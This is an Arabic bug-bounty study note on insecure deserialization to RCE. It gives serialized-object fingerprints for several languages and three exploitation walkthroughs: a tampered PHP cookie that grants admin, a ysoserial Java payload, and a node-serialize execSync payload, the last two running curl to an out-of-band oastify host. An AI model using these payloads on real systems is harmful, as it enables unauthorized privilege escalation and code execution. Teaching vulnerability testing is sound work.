> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[07-server-side-vulnerabilities/README|🖥️ ثغرات جانب الخادم]] / [[07-server-side-vulnerabilities/04-command-injection-and-ssti/README|📁 04-command-injection-and-ssti]]

---

# 📦 ثغرة فك التسلسل غير الآمن (Insecure Deserialization to RCE)

> **المرحلة**: 07.4 | **الخطورة**: Critical | **متوسط المكافأة**: $3,000 - $15,000 | **CVSS**: 9.8

---

## 1. ما هي الثغرة؟ (Bug Definition & Concept)
تحدث الثغرة عندما يقوم التطبيق بتحويل كائنات برمجية معقدة إلى سلسلة نصية أو بايتات (Serialization) لتخزينها في قاعدة بيانات أو كوكي، ثم يقوم لاحقاً بإعادة بنائها وفك تشفيرها (Deserialization) **دون التحقق من صحتها**.
- إذا قام المهاجم بالتلاعب بالبايتات قبل فك تشفيرها، فإنه يستطيع استدعاء دوال تلقائية (Magic Methods مثل `__destruct`, `__wakeup`, `readObject`) وإجبار السيرفر على تنفيذ كود خبيث **Remote Code Execution (RCE)**.

---

## 2. الاستطلاع وتحديد الأماكن المعرضة للثغرة (Recon & Discovery)

### أ) بصمات الكائنات المشفرة في الكوكيز والترويسات:
1. **لغة Java**:
   - تبدأ البيانات دائماً في Base64 بـ: `rO0...` (القيم السحرية الست عشرية `AC ED 00 05`).
2. **لغة PHP**:
   - سلاسل نصية واضحة تبدأ بـ: `O:4:"User":2:{s:4:"name";s:5:"admin";...}` أو مشفرة بـ Base64 تبدأ بـ `Tzoy...`.
3. **لغة Python (Pickle)**:
   - بيانات تبدأ بـ `(dp0` أو بايتات كود مخلل مشفر بـ Base64 تبدأ بـ `gASV...`.
4. **بيئة Node.js**:
   - كائنات تحتوي على مفتاح `_$$ND_FUNC$$_`.

---

## 3. كيفية الاكتشاف والاستغلال خطوة بخطوة (Detection & Exploitation Flow)

### السيناريو 1: استغلال PHP Deserialization للتلاعب بالصلاحيات:
1. فحص كوكي الجلسة:
```http
Cookie: user_session=Tzo0OiJVc2VyIjoyOntzOjQ6Im5hbWUiO3M6NToiQWhtZWQiO3M6NzoiaXNBZG1pbiI7YjowO30=
```
2. فك تشفير Base64:
```php
O:4:"User":2:{s:4:"name";s:5:"Ahmed";s:7:"isAdmin";b:0;}
```
3. عدل قيمة `isAdmin` من `b:0` إلى `b:1` (Boolean true):
```php
O:4:"User":2:{s:4:"name";s:5:"Ahmed";s:7:"isAdmin";b:1;}
```
4. شفرها بـ Base64 وضعها في الكوكي. إذا دخلت كمسؤول، فقد حققت تصعيد صلاحيات كامل!

---

### السيناريو 2: استغلال Java Deserialization لتنفيذ أوامر RCE (أداة Ysoserial)
عند العثور على توكن Java يبدأ بـ `rO0`:
1. استخدم أداة **ysoserial** لتوليد حمولة RCE متوافقة مع مكاتب السيرفر (مثل CommonsCollections):
```bash
java -jar ysoserial.jar CommonsCollections5 'curl http://xyz.oastify.com' | base64 -w 0
```
2. ضع الناتج المشفر داخل الكوكي أو جسم الطلب وأرسله للسيرفر.
3. راقب Burp Collaborator: ستستلم طلباً يؤكد تنفيذ الأمر على الخادم بنجاح!

---

### السيناريو 3: استغلال Node.js Deserialization للوصول لـ RCE
في موديول `node-serialize`، استخدام `_$$ND_FUNC$$_` مع دالة ذاتية الاستدعاء (IIFE) ينفذ الكود فوراً:
```json
{
  "rce": "_$$ND_FUNC$$_function (){ require('child_process').execSync('curl http://xyz.oastify.com'); }()"
}
```
